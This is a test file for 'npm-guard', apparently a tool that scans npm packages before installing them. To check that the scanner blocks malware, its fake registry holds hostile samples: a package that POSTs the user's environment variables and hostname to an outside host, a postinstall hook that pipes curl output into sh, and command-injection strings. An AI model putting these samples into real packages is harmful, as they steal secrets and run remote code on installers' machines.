// `npm-guard install`: atualiza só o lockfile, analisa e só então instala. O gerenciador é simulado (`run`), sem rede.
import test from "node:test";
import assert from "node:assert/strict";
import { existsSync, mkdirSync, mkdtempSync, readFileSync, writeFileSync } from "node:fs";
import { spawnSync } from "node:child_process";
import { fileURLToPath } from "node:url";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { findProject, installCommand, lockCommand, mistyped, ownScripts, safeInstall, validSpec, verdict } from "../dist/safe-install.js";
import { installFakeRegistry } from "./_helpers.mjs";

process.env.NPM_GUARD_CACHE_DIR = mkdtempSync(join(tmpdir(), "ng-cache-"));
const folder = (files = {}) => {
  const dir = mkdtempSync(join(tmpdir(), "ng-inst-"));
  for (const [f, text] of Object.entries(files)) { mkdirSync(join(dir, f, ".."), { recursive: true }); writeFileSync(join(dir, f), typeof text === "string" ? text : JSON.stringify(text)); }
  return dir;
};

test("só pacotes do registry, e nada que o cmd.exe do Windows interprete", () => {
  for (const s of ["express", "express@4.18.2", "@scope/pkg", "@scope/pkg@^1.0.0", "a@>=1.0.0 <2.0.0", "a@latest", "a@1.x || 2.x", "novo@npm:lodash@4.17.21", "novo@npm:@s/p@^1", "a@"]) assert.ok(validSpec(s), s);
  for (const s of ["github:a/b", "a/b", "./x", "../x", "https://x.invalid/a.tgz", "a@https://x.invalid/a.tgz", "a@github:b/c", "a@file:../x", "-g", "--registry=x", "a@%PATH%", 'a@1"&calc', "a@1\ncalc", "a@$(x)", "", "@/x", "a b"])
    assert.ok(!validSpec(s), s);
});

test("o gerenciador é o do lockfile; sem lockfile, o do packageManager ou o npm", () => {
  const of = (files) => findProject(folder(files)).manager;
  assert.equal(of({}), "npm");
  assert.equal(of({ "package.json": { packageManager: "pnpm@12.0.0" } }), "pnpm");
  assert.equal(of({ "package-lock.json": "{}" }), "npm");
  assert.equal(of({ "pnpm-lock.yaml": "lockfileVersion: '9.0'\n" }), "pnpm");
  assert.equal(of({ "bun.lock": "{}" }), "bun");
  assert.equal(of({ "yarn.lock": "__metadata:\n  version: 8\n" }), "yarn");
  assert.throws(() => of({ "yarn.lock": "# yarn lockfile v1\n" }), /yarn 1/);
  assert.equal(of({ "yarn.lock": "" }), "yarn", "projeto novo do yarn 2+");
  assert.equal(of({ "package.json": { packageManager: "yarn@4.19.0" } }), "yarn");
  assert.equal(of({ "yarn.lock": "", "package-lock.json": "{}" }), "npm");
  assert.throws(() => of({ "bun.lockb": "x" }), /bun\.lockb/);
  assert.throws(() => of({ "package-lock.json": "{}", "bun.lock": "{}" }), /mais de um gerenciador \(npm, bun\)/);
  assert.equal(of({ "package-lock.json": "{}", "bun.lock": "{}", "package.json": { packageManager: "bun@1.3.0" } }), "bun");
});

test("dentro de um workspace, o lockfile é o da raiz; uma pasta acima que não é workspace é outro projeto", () => {
  const ws = folder({ "package.json": { workspaces: ["packages/*"] }, "package-lock.json": "{}", "packages/a/package.json": {} });
  assert.equal(findProject(join(ws, "packages", "a")).root, ws);
  const other = folder({ "package.json": {}, "pnpm-lock.yaml": "lockfileVersion: '9.0'\n", "sub/package.json": {} });
  assert.deepEqual(findProject(join(other, "sub")), { root: join(other, "sub"), manager: "npm" });
});

test("antes da análise, o comando nunca instala nem roda scripts", () => {
  for (const m of ["npm", "pnpm", "yarn", "bun"]) {
    const cmd = lockCommand(m, ["a@1"], { dev: true, exact: true });
    assert.equal(cmd[0], m);
    assert.equal(cmd.at(-1), "a@1");
    assert.ok(cmd.some((a) => /^--(package-lock-only|lockfile-only|mode=update-lockfile)$/.test(a)), cmd.join(" "));
    assert.ok(m === "yarn" || cmd.includes("--ignore-scripts"), cmd.join(" "));
    assert.ok(installCommand(m, { ignoreScripts: true }).some((a) => /^--(ignore-scripts|mode=skip-build)$/.test(a)));
  }
});

test("sem pacote, o comando é o de instalar o projeto, e os scripts dele são mostrados", async () => {
  for (const m of ["npm", "pnpm", "yarn", "bun"]) assert.equal(lockCommand(m, [], {})[1], "install", m);
  const root = folder({ "package.json": { scripts: { postinstall: "node x.js", test: "t", prepare: "husky" } } });
  assert.deepEqual(ownScripts(root), ["postinstall: node x.js", "prepare: husky"]);
  assert.deepEqual(ownScripts(folder({ "package.json": {} })), []);
  await assert.rejects(safeInstall({ cwd: folder(), specs: [], scan: {}, show() {}, confirm: async () => true, run: async () => assert.fail("rodou") }), /Não há package\.json/);
});

test("numa subpasta sem package.json (src/), vale o projeto de cima: é nele que o gerenciador grava", async () => {
  // Antes, o npm mudava o package.json de cima, e o npm-guard não via nem o lockfile nem o que desfazer.
  const before = { "package.json": '{"name":"p"}', "package-lock.json": '{"lockfileVersion":3,"packages":{}}' };
  const dir = folder({ ...before, "src/lib/a.js": "" });
  const cwds = [];
  const run = async (_argv, cwd) => {
    cwds.push(cwd);
    writeFileSync(join(dir, "package.json"), '{"name":"p","dependencies":{"x":"1.0.0"}}');
    writeFileSync(join(dir, "package-lock.json"), "estragado");
    return { code: 1, output: "falhou" };
  };
  const r = await safeInstall({ cwd: join(dir, "src", "lib"), specs: ["x@1.0.0"], dryRun: true, scan: {}, show() {}, confirm: async () => true, run });
  assert.deepEqual([r.status, cwds], ["failed", [dir]]);
  for (const f of Object.keys(before)) assert.equal(readFileSync(join(dir, f), "utf8"), before[f], f);
  // A configuração que roda código, na pasta de cima, também é vista antes de chamar o gerenciador.
  const pnpm = folder({ "package.json": {}, "pnpm-lock.yaml": "lockfileVersion: '9.0'\n", ".pnpmfile.cjs": "", "src/a.js": "" });
  let asked;
  const refused = await safeInstall({ cwd: join(pnpm, "src"), specs: ["x"], scan: {}, show() {}, confirm: async () => true, trust: async (items) => { asked = items; return false; },
    run: async (argv) => (argv[1] === "config" ? { code: 0, output: "pnpmfile=undefined\nglobal-pnpmfile=undefined\n" } : assert.fail("rodou")) });
  assert.deepEqual([refused.status, asked], ["refused", [".pnpmfile.cjs"]]);
});

test("monorepo: vale o lockfile da raiz, mesmo com um lockfile esquecido na pasta do pacote", async () => {
  const ws = (patterns, files = {}) => folder({ "package.json": { workspaces: patterns }, "pk/a/package.json": {}, "pk/fora/package.json": {}, ...files });
  const rootOf = (dir, sub) => (findProject(join(dir, sub)).root === dir ? "raiz" : "pasta");
  for (const p of [["pk/*"], ["./pk/a/"], ["pk/**"], ["**"], { packages: ["pk/*"] }, ["{pk,apps}/*"], ["pk/?"]])
    for (const files of [{}, { "pk/a/package-lock.json": "{}" }, { "package-lock.json": "{}", "pk/a/package-lock.json": "{}" }]) assert.equal(rootOf(ws(p, files), "pk/a"), "raiz", JSON.stringify([p, files]));
  for (const p of [["pk/*", "!pk/fora"], ["pk/a"], ["apps/*"], [], ["pk"], ["*"], ["p.*/fora"], ["**".repeat(300)]]) assert.equal(rootOf(ws(p, { "package-lock.json": "{}" }), "pk/fora"), "pasta", JSON.stringify(p));
  for (const yaml of ["packages:\n  - pk/*\n", "packages:\n- 'pk/*' # c\n\n# x\n- \"!pk/fora\"\ncatalog:\n  a: 1\n", "packages: ['pk/a', \"x\"]\r\n"]) {
    const dir = folder({ "package.json": {}, "pnpm-workspace.yaml": yaml, "pk/a/package.json": {}, "pk/fora/package.json": {} });
    assert.equal(rootOf(dir, "pk/a"), "raiz", yaml);
    if (yaml.includes("fora") || yaml.includes("[")) assert.equal(rootOf(dir, "pk/fora"), "pasta", yaml);
  }
  // O yarn usa o yarn.lock mais próximo.
  assert.equal(rootOf(ws(["pk/*"], { "yarn.lock": "__metadata:\n", "pk/a/yarn.lock": "__metadata:\n" }), "pk/a"), "pasta");
});

test("o que o gerenciador gravou em outra pasta também é analisado; e pacote fora do lockfile nunca é instalado", async () => {
  const lock = (name) => JSON.stringify({ lockfileVersion: 3, packages: name ? { [`node_modules/${name}`]: { version: "1.0.0", resolved: `https://registry.npmjs.org/${name}/-/${name}-1.0.0.tgz`, integrity: "sha512-x" } } : {} });
  // O pnpm-workspace.yaml só com configurações não diz que `a` faz parte: a raiz fica desconhecida até o gerenciador gravar.
  const dir = folder({ "package.json": {}, "pnpm-workspace.yaml": "autoInstallPeers: true\n", "a/package.json": {}, "a/package-lock.json": lock() });
  const go = (write) => {
    const ran = [], shown = [];
    return safeInstall({ cwd: join(dir, "a"), specs: ["ruim@1.0.0"], scan: { concurrency: 1, useCache: false, prodOnly: false, osv: false }, show: (r) => shown.push(r.entries.map((e) => e.dep.name)), confirm: async () => false,
      run: async (argv) => { ran.push(argv.join(" ")); write(); return { code: 0, output: "" }; } }).catch((e) => e).then((r) => ({ r, ran, shown }));
  };
  const fake = installFakeRegistry({ ruim: { "1.0.0": { files: { "package.json": '{"name":"ruim","version":"1.0.0"}', "index.js": "1" } } } });
  try {
    const other = await go(() => writeFileSync(join(dir, "package-lock.json"), lock("ruim")));
    assert.deepEqual(other.shown, [["ruim"]]);
    assert.notEqual(other.r.status, "installed");
    assert.ok(!existsSync(join(dir, "package-lock.json")));
    const nowhere = await go(() => {});
    assert.match(nowhere.r.message, /"ruim" não está no lockfile/);
    assert.equal(nowhere.ran.length, 1);
  } finally { fake.restore(); }
});

test("projeto do yarn 2+ numa máquina com o yarn 1: para antes de instalar qualquer coisa", async () => {
  const BERRY = "__metadata:\n  version: 8\n";
  const go = async (version, lock) => {
    const cwd = folder({ "package.json": {}, "yarn.lock": lock }), ran = [];
    const run = async (argv) => { ran.push(argv.join(" ")); return argv[1] === "--version" ? version : { code: 1, output: "fim do teste" }; };
    const r = await safeInstall({ cwd, specs: ["a@1.0.0"], scan: {}, show() {}, confirm: async () => true, run }).catch((e) => e);
    return { r, ran, lock: readFileSync(join(cwd, "yarn.lock"), "utf8") };
  };
  for (const lock of [BERRY, ""]) for (const output of ["1.22.22\n", "0.32.1\n", ""]) {
    const { r, ran, lock: after } = await go({ code: 0, output }, lock);
    assert.match(r.message, /yarn 1/);
    assert.deepEqual(ran, ["yarn --version"]);
    assert.equal(after, lock);
  }
  // O yarn 1 num projeto com "packageManager" de outra versão recusa sozinho: a mensagem dele aparece.
  const refused = await go({ code: 1, output: "error This project's package.json defines…" }, BERRY);
  assert.deepEqual([refused.r.status, refused.ran.length], ["failed", 1]);
  for (const output of ["4.19.0\n", "10.0.1\n", "aviso\n3.8.7\n"]) assert.match((await go({ code: 0, output }, BERRY)).ran[1], /^yarn add --mode=update-lockfile/);
});

test("nome digitado quase igual ao de um pacote bem mais baixado: pergunta; vindo como dependência de outro, não", () => {
  const entry = (name, resembles, allowed = false) => ({ dep: { name, version: "1.0.0" }, allowed, report: { name, level: "BAIXO", resembles } });
  const r = { entries: [entry("expresss", "express"), entry("limpo")], skipped: [] };
  assert.equal(verdict(r, ["expresss@^1"]), "attention");
  assert.equal(verdict(r, ["x@npm:expresss@1"]), "attention");
  assert.equal(verdict(r, ["limpo"]), "ok");
  assert.deepEqual(mistyped(r, ["expresss"]).map((x) => x.resembles), ["express"]);
  assert.equal(verdict({ entries: [entry("expresss", "express", true)], skipped: [] }, ["expresss"]), "ok");
});

/** Um npm de mentira: escreve o lockfile com o pacote pedido e anota os comandos. */
function project(files) {
  const cwd = folder(files), ran = [];
  const run = async (argv) => {
    ran.push(argv.join(" "));
    if (!argv.includes("--package-lock-only")) return { code: 0, output: "" };
    const spec = argv.at(-1), at = spec.lastIndexOf("@"), name = spec.slice(0, at), version = spec.slice(at + 1);
    writeFileSync(join(cwd, "package.json"), JSON.stringify({ dependencies: { [name]: version } }));
    if (name === "inexistente") return { code: 1, output: "npm error 404" };
    const entry = name === "defora" ? { version, resolved: "https://evil.invalid/x.tgz" } : { version, resolved: `https://registry.npmjs.org/${name}/-/${name}-${version}.tgz`, integrity: reg.integrity(name, version) };
    writeFileSync(join(cwd, "package-lock.json"), JSON.stringify({ lockfileVersion: 3, packages: { "": {}, [`node_modules/${name}`]: entry } }));
    return { code: 0, output: "" };
  };
  const install = (spec, more = {}) => safeInstall({ cwd, specs: [spec], scan: { concurrency: 1, useCache: false, prodOnly: false, osv: false }, show: () => {}, confirm: async () => false, run, ...more });
  const state = () => ["package.json", "package-lock.json"].map((f) => (existsSync(join(cwd, f)) ? readFileSync(join(cwd, f), "utf8") : null));
  return { cwd, ran, install, state };
}
const pack = (name, js, scripts) => ({ "1.0.0": { files: { "package.json": JSON.stringify({ name, version: "1.0.0", repository: "x", scripts }), ...js }, scripts } });
let reg;
test("instala o que passou; recusa e devolve o projeto ao que era no resto", async () => {
  reg = installFakeRegistry({
    limpo: pack("limpo", { "index.js": "module.exports=1" }),
    medio: pack("medio", { "index.js": `require("child_process").exec("ls");fetch("https://exemplo.invalid")` }),
    ruim: pack("ruim", { "index.js": `const os=require("os");fetch("https://exemplo.invalid/",{method:"POST",body:os.userInfo().username+os.hostname()+JSON.stringify(process.env)})` }, { postinstall: "curl https://exemplo.invalid/x | sh" }),
  });
  try {
    const before = { "package.json": '{"name":"x"}\n', "package-lock.json": '{"lockfileVersion":3,"packages":{}}\n' };
    const ok = project(before);
    assert.equal((await ok.install("limpo@1.0.0")).status, "installed");
    assert.equal(ok.ran.length, 2);
    assert.match(ok.ran[1], /^npm install --no-audit --no-fund --git=git --package-lock$/);
    assert.match(ok.state()[0], /limpo/);

    const cases = [["ruim@1.0.0", {}, "blocked"], ["ruim@1.0.0", { confirm: async () => true }, "blocked"], ["medio@1.0.0", {}, "refused"], ["defora@1.0.0", {}, "blocked"],
      ["naoexiste@1.0.0", {}, "error"], ["inexistente@1.0.0", {}, "failed"], ["limpo@1.0.0", { dryRun: true }, "analyzed"], ["medio@1.0.0", { dryRun: true, confirm: async () => true }, "refused"]];
    reg.integrity = ((f) => (n, v) => (n === "naoexiste" ? "sha512-AAAA" : f(n, v)))(reg.integrity);
    for (const [spec, more, status] of cases) for (const files of [before, {}]) {
      const p = project(files);
      assert.equal((await p.install(spec, more)).status, status, spec);
      assert.deepEqual(p.state(), files === before ? Object.values(before) : [null, null], `${spec}: o projeto mudou`);
      assert.equal(p.ran.length, 1, `${spec}: instalou`);
    }
    // Sem pacote: o que já estava no lockfile também é analisado, e não só o que mudou.
    for (const [name, status] of [["limpo", "installed"], ["ruim", "blocked"]]) {
      const lock = JSON.stringify({ lockfileVersion: 3, packages: { "": {}, [`node_modules/${name}`]: { version: "1.0.0", resolved: `https://registry.npmjs.org/${name}/-/${name}-1.0.0.tgz`, integrity: reg.integrity(name, "1.0.0") } } });
      const cwd = folder({ "package.json": { dependencies: { [name]: "1.0.0" } }, "package-lock.json": lock });
      const r = await safeInstall({ cwd, specs: [], scan: { concurrency: 1, useCache: false, prodOnly: false, osv: false }, show: () => {}, confirm: async () => false, run: async () => ({ code: 0, output: "" }) });
      assert.equal(r.status, status, name);
    }
    const yes = project(before);
    assert.equal((await yes.install("medio@1.0.0", { confirm: async () => true })).status, "installed");
    // Aprovado no .npm-guard.json: passa.
    const allowed = project({ ...before, ".npm-guard.json": { allow: { ruim: ["1.0.0"] } } });
    assert.equal((await allowed.install("ruim@1.0.0")).status, "installed");
  } finally { reg.restore(); }
});

test("numa subpasta, o allow grava onde é lido; e o scan avisa quando o lockfile dali não é o usado", () => {
  const cli = (cwd, ...args) => spawnSync(process.execPath, [fileURLToPath(new URL("../dist/cli.js", import.meta.url)), ...args], { cwd, encoding: "utf8", env: { ...process.env, NPM_GUARD_LANG: "pt" } });
  const empty = '{"lockfileVersion":3,"packages":{}}';
  const dir = folder({ "package.json": { workspaces: ["pk/*"] }, "package-lock.json": empty, "pk/a/package.json": {}, "pk/a/package-lock.json": empty, "pk/b/src/x.js": "", "solto/package-lock.json": empty });
  assert.equal(cli(join(dir, "pk", "b", "src"), "allow", "ms@2.1.3").status, 0);
  assert.deepEqual(JSON.parse(readFileSync(join(dir, ".npm-guard.json"), "utf8")).allow, { ms: ["2.1.3"] });
  const nested = cli(join(dir, "pk", "a"), "scan");
  assert.match(nested.stderr, /faz parte do workspace de \.\.[\\/]\.\., e o lockfile usado/);
  for (const sub of [".", "solto"]) assert.doesNotMatch(cli(join(dir, sub), "scan").stderr, /workspace/);
});
